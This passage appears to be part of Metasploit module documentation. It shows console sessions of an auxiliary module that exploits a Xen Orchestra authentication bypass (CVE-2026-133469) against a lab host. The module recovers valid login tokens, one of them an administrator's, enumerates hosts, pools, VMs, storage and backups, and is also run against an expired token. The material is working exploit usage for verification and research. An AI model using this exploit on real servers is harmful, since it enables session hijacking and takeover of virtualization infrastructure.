msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated none token for brice: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216200045_default_10.5.134.138_xen_orchestra.au_199954.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run AutoCheck=false verbose=true
[*] Running module against 10.5.134.138
[!] AutoCheck is disabled, proceeding with exploitation
[+] Validated none token for brice: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216200046_default_10.5.134.138_xen_orchestra.au_508611.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_HOSTS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated none token for brice: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216200046_default_10.5.134.138_xen_orchestra.au_072994.json
[*] Listing inventory as brice (none)
[*] Requesting the hosts collection
[+] Saved 0 hosts object(s) to /tmp/msf-xo-config/loot/20261216200046_default_10.5.134.138_xen_orchestra.ho_634121.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_POOLS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated none token for brice: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216200046_default_10.5.134.138_xen_orchestra.au_743622.json
[*] Listing inventory as brice (none)
[*] Requesting the pools collection
[+] Saved 0 pools object(s) to /tmp/msf-xo-config/loot/20261216200046_default_10.5.134.138_xen_orchestra.po_415556.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_VMS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated none token for brice: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216200047_default_10.5.134.138_xen_orchestra.au_249107.json
[*] Listing inventory as brice (none)
[*] Requesting the vms collection
[+] Saved 0 vms object(s) to /tmp/msf-xo-config/loot/20261216200047_default_10.5.134.138_xen_orchestra.vm_859303.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_STORAGE verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated none token for brice: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216200047_default_10.5.134.138_xen_orchestra.au_224366.json
[*] Listing inventory as brice (none)
[*] Requesting the srs collection
[+] Saved 0 srs object(s) to /tmp/msf-xo-config/loot/20261216200047_default_10.5.134.138_xen_orchestra.sr_280124.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_BACKUPS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated none token for brice: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216200047_default_10.5.134.138_xen_orchestra.au_974387.json
[*] Listing inventory as brice (none)
[*] Requesting the backup-repositories collection
[+] Saved 0 backup-repositories object(s) to /tmp/msf-xo-config/loot/20261216200048_default_10.5.134.138_xen_orchestra.ba_619588.json
[*] Requesting the backup-jobs collection
[+] Saved 0 backup-jobs object(s) to /tmp/msf-xo-config/loot/20261216200048_default_10.5.134.138_xen_orchestra.ba_741728.json
[*] Requesting the backup-archives collection
[+] Saved 0 backup-archives object(s) to /tmp/msf-xo-config/loot/20261216200048_default_10.5.134.138_xen_orchestra.ba_657149.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set ACTION LIST_HOSTS
ACTION => LIST_HOSTS
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set TOKEN <TOKEN>
TOKEN => <TOKEN>
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > check
[*] 10.5.134.138:8080 - The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_HOSTS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as brice with permission none
[*] Listing inventory as brice (none)
[*] Requesting the hosts collection
[+] Saved 0 hosts object(s) to /tmp/msf-xo-config/loot/20261216200048_default_10.5.134.138_xen_orchestra.ho_884856.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_POOLS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as brice with permission none
[*] Listing inventory as brice (none)
[*] Requesting the pools collection
[+] Saved 0 pools object(s) to /tmp/msf-xo-config/loot/20261216200048_default_10.5.134.138_xen_orchestra.po_019836.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_VMS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as brice with permission none
[*] Listing inventory as brice (none)
[*] Requesting the vms collection
[+] Saved 0 vms object(s) to /tmp/msf-xo-config/loot/20261216200049_default_10.5.134.138_xen_orchestra.vm_783648.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_STORAGE verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as brice with permission none
[*] Listing inventory as brice (none)
[*] Requesting the srs collection
[+] Saved 0 srs object(s) to /tmp/msf-xo-config/loot/20261216200049_default_10.5.134.138_xen_orchestra.sr_377622.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run action=LIST_BACKUPS verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[!] The service is running, but could not be validated. The supplied token authenticated successfully; CVE-2026-133469 was not tested
[+] Authenticated as brice with permission none
[*] Listing inventory as brice (none)
[*] Requesting the backup-repositories collection
[+] Saved 0 backup-repositories object(s) to /tmp/msf-xo-config/loot/20261216200049_default_10.5.134.138_xen_orchestra.ba_931457.json
[*] Requesting the backup-jobs collection
[+] Saved 0 backup-jobs object(s) to /tmp/msf-xo-config/loot/20261216200049_default_10.5.134.138_xen_orchestra.ba_558977.json
[*] Requesting the backup-archives collection
[+] Saved 0 backup-archives object(s) to /tmp/msf-xo-config/loot/20261216200049_default_10.5.134.138_xen_orchestra.ba_847327.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > exit -y
```

### Normally expired token

After removing the nonadministrator account and its token, an administrator token was created with `expiresIn`
set to `60 seconds`. The console remained open while the token expired normally. Recovery worked before
expiry, and both authentication paths were rejected afterward.

```text
msf > use auxiliary/gather/xen_orchestra_auth_bypass_cve_2026_133469
[*] Setting default action RECOVER_TOKENS - view all 6 actions with the show actions command
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set RHOSTS 10.5.134.138
RHOSTS => 10.5.134.138
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set RPORT 8080
RPORT => 8080
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set SSL false
[!] Changing the SSL option's value may require changing RPORT!
SSL => false
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > unset Proxies
Unsetting Proxies...
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > unset TOKEN
Unsetting TOKEN...
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set VERBOSE true
VERBOSE => true
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > check
[+] 10.5.134.138:8080 - The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. The empty-object token disclosed 1 login token(s) after an invalid string token was rejected
[+] Validated admin token for admin@admin.net: <TOKEN>
[+] Saved 1 validated token(s) to /tmp/msf-xo-config/loot/20261216200105_default_10.5.134.138_xen_orchestra.au_598506.json
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > check
[*] 10.5.134.138:8080 - The target is not exploitable. The empty-object token was rejected; the server may be patched or have no usable first token
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[-] Auxiliary aborted due to failure: not-vulnerable: The target is not exploitable. The empty-object token was rejected; the server may be patched or have no usable first token "set ForceExploit true" to override check result.
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set ACTION LIST_HOSTS
ACTION => LIST_HOSTS
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > set TOKEN <TOKEN>
TOKEN => <TOKEN>
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > check
[*] 10.5.134.138:8080 - Cannot reliably check exploitability. TOKEN did not authenticate a Xen Orchestra user (HTTP 401); unset TOKEN to test the vulnerability
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > run verbose=true
[*] Running module against 10.5.134.138
[*] Running automatic check ("set AutoCheck false" to disable)
[-] Auxiliary aborted due to failure: unknown: Cannot reliably check exploitability. TOKEN did not authenticate a Xen Orchestra user (HTTP 401); unset TOKEN to test the vulnerability "set ForceExploit true" to override check result.
[*] Auxiliary module execution completed
msf auxiliary(gather/xen_orchestra_auth_bypass_cve_2026_133469) > exit -y
```

[source-install]: https://docs.xen-orchestra.com/getting-started/install-from-sources/
